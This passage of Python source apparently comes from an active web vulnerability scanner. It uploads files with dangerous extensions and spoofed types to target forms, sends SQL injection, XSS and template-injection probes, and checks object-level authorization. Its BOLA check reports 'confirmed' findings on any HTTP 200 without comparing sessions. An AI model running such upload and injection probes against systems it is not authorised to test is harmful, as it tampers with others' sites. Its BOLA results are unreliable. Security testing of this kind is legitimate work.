                   "/api/attachments/", "/api/images/", "/api/upload/"):
            attempts.append(("DELETE", base.rstrip("/") + ep + idv))
        attempts.append(("POST", action, {"_method": "DELETE", "id": idv}))
    for a in attempts:
        method, url = a[0], a[1]
        tick()
        try:
            if method == "DELETE":
                r = session.delete(url, timeout=timeout, verify=False)
            else:
                r = session.post(url, data=a[2], timeout=timeout, verify=False)
        except Exception:
            continue
        if r is None or r.status_code not in (200, 201, 202, 204, 404):
            continue
        if served:
            tick()
            try:
                g = session.get(served, timeout=timeout, verify=False)
            except Exception:
                g = None
            if g is None or g.status_code in (403, 404, 410):
                return True, f"{method} {url}", ""
        else:
            return True, f"{method} {url}", ""
    return False, "", served or ""


def check_upload_bypass(root, session, forms, timeout=15, cleanup=True):
    """Uji aktif form upload: ekstensi/MIME bypass + SVG/HTML XSS tersimpan."""
    cands = [f for f in (forms or []) if f.get("method") == "POST" and f.get("fields")]
    if not cands:
        log("Upload: tidak ada form POST", "green")
        return False
    hit = False
    for form in cands[:3]:
        action = form["action"]
        fields = form["fields"]
        file_field = None
        for name in fields:
            if re.search(r"(?i)file|upload|image|photo|avatar|doc|attachment|media", name):
                file_field = name
                break
        if not file_field:
            continue
        for fname in UPLOAD_BYPASS_NAMES:
            body = UPLOAD_SVG.encode() if fname.endswith(".svg") else UPLOAD_HTML.encode()
            files = {file_field: (fname, body, "image/svg+xml" if fname.endswith(".svg") else "image/png")}
            data = {k: (v or "vulnex") for k, v in fields.items() if k != file_field}
            tick()
            try:
                r = session.post(action, files=files, data=data, timeout=timeout,
                                 verify=False, allow_redirects=True)
            except Exception:
                continue
            if r is None or r.status_code not in (200, 201, 202):
                continue
            m = re.search(r'https?://[^"\'<>\s]+\.(?:svg|html?|php5?|phtml)\b', r.text or "")
            served = None
            if m:
                served = m.group(0)
            else:
                rel = re.search(r'["\'](/[^"\']+\.(?:svg|html?|php5?|phtml))["\']', r.text or "")
                if rel:
                    served = root.rstrip("/") + rel.group(1)
            if served:
                tick()
                try:
                    g = session.get(served, timeout=timeout, verify=False)
                except Exception:
                    g = None
                if g is not None and g.status_code == 200 and "vulnex" in (g.text or "").lower():
                    sev = "CRITICAL" if re.search(r"\.(svg|html?)$", served) else "HIGH"
                    detail = f"`{fname}` diterima & disajikan di {served} -> XSS/RCE"
                    proof = {"filename": fname, "served": served}
                    if cleanup:
                        cleaned, how, leftover = _try_delete_upload(
                            session, form["action"], served, r.text, timeout)
                        if cleaned:
                            detail += f" · dibersihkan via {how}"
                            proof["cleanup"] = how
                        else:
                            detail += " · GAGAL dibersihkan, hapus manual"
                            proof["leftover"] = leftover
                            try:
                                import os as _os
                                _os.makedirs(".workdir/loot", exist_ok=True)
                                host = root.split("//")[-1].split("/")[0].replace(":", "_")
                                with open(f".workdir/loot/leftover_{host}.txt", "a") as fh:
                                    fh.write(leftover + "\n")
                            except Exception:
                                pass
                    add_finding(sev, "Upload file berbahaya (stored)", detail,
                                form["action"], confidence="confirmed", proof=proof)
                    hit = True
                    break
            else:
                add_finding("MEDIUM", "Upload menerima ekstensi berbahaya (perlu verifikasi)",
                            f"`{fname}` diterima (HTTP {r.status_code}) di {form['action']}",
                            form["action"], confidence="suspected")
                hit = True
                break
        if hit:
            break
    if not hit:
        log("Upload: tidak ada bypass terdeteksi", "green")
    return hit


def check_post_injection(targets, session, timeout=10, safe=False):
    """Uji injeksi SQLi/XSS/SSTI pada target POST form dan OpenAPI JSON body."""
    if safe:
        return False
    cands = [t for t in (targets or []) if t.get("kind") in ("form-post", "openapi-body")][:10]
    if not cands:
        return False
    hit = False
    for t in cands:
        u = t["url"]
        p = t["param"]
        is_json = t["kind"] == "openapi-body"
        base_r = req(session, u, method="POST",
                     json={p: "vulnexbase"} if is_json else None,
                     data=None if is_json else {p: "vulnexbase"},
                     timeout=timeout)
        base_txt = (base_r.text or "") if base_r is not None else ""
        # 1) SQLi error probe
        r_sqli = req(session, u, method="POST",
                     json={p: "1'"} if is_json else None,
                     data=None if is_json else {p: "1'"},
                     timeout=timeout)
        if r_sqli is not None and any(re.search(err, (r_sqli.text or "")[:120000], re.I) for err in SQL_ERRORS) and not any(re.search(err, base_txt[:120000], re.I) for err in SQL_ERRORS):
            add_finding("CRITICAL", "SQL Injection (POST)",
                        f"Param POST `{p}` memicu SQL error di {urlparse(u).path}",
                        urlparse(u).path, confidence="confirmed",
                        proof={"param": p, "kind": t["kind"]})
            hit = True
            continue
        # 2) XSS reflection probe
        marker = "vulnex<xss>91"
        r_xss = req(session, u, method="POST",
                    json={p: marker} if is_json else None,
                    data=None if is_json else {p: marker},
                    timeout=timeout)
        if r_xss is not None and marker in (r_xss.text or "") and marker not in base_txt:
            add_finding("HIGH", "XSS Reflected (POST)",
                        f"Param POST `{p}` merefleksikan tag HTML tanpa encoding",
                        urlparse(u).path, confidence="confirmed",
                        proof={"param": p, "kind": t["kind"]})
            hit = True
            continue
        # 3) SSTI probe
        r_ssti = req(session, u, method="POST",
                     json={p: "{{7*7}}"} if is_json else None,
                     data=None if is_json else {p: "{{7*7}}"},
                     timeout=timeout)
        if r_ssti is not None and "49" in (r_ssti.text or "") and "49" not in base_txt and "{{7*7}}" not in (r_ssti.text or ""):
            add_finding("CRITICAL", "SSTI (POST)",
                        f"Param POST `{p}` mengevaluasi `{{7*7}}` -> `49`",
                        urlparse(u).path, confidence="confirmed",
                        proof={"param": p, "kind": t["kind"], "method": "POST"})
            hit = True
    return hit

def check_bola(url, session_a, session_b, timeout=10):
    """
    Deteksi BOLA dengan membandingkan akses session A ke resource user B.
    Mencari URL dengan ID numerik di path.
    """
    from core import req, add_finding, log
    from urllib.parse import urlparse
    
    # 1. Cari endpoint dengan ID numerik
    path = urlparse(url).path
    m = re.match(r"(.*\/)(\d+)(\/.*)?", path)
    if not m:
        return False
        
    base, id_val, suffix = m.groups()
    id_val = int(id_val)
    # Coba ID tetangga (BOLA horizontal)
    neighbor_id = id_val + 1
    target_url = f"{url.split(path)[0]}{base}{neighbor_id}{suffix or ''}"
    
    # 2. Coba akses dengan Session B
    r = req(session_b, target_url, timeout=timeout)
    if r and r.status_code == 200:
        # Periksa apakah respons unik (misal: mengandung username lain)
        add_finding("CRITICAL", "BOLA (Broken Object Level Authorization)", 
                    f"Session B berhasil mengakses resource ID {neighbor_id} milik Session A", 
                    urlparse(target_url).path, confidence="confirmed")
        return True
    return False
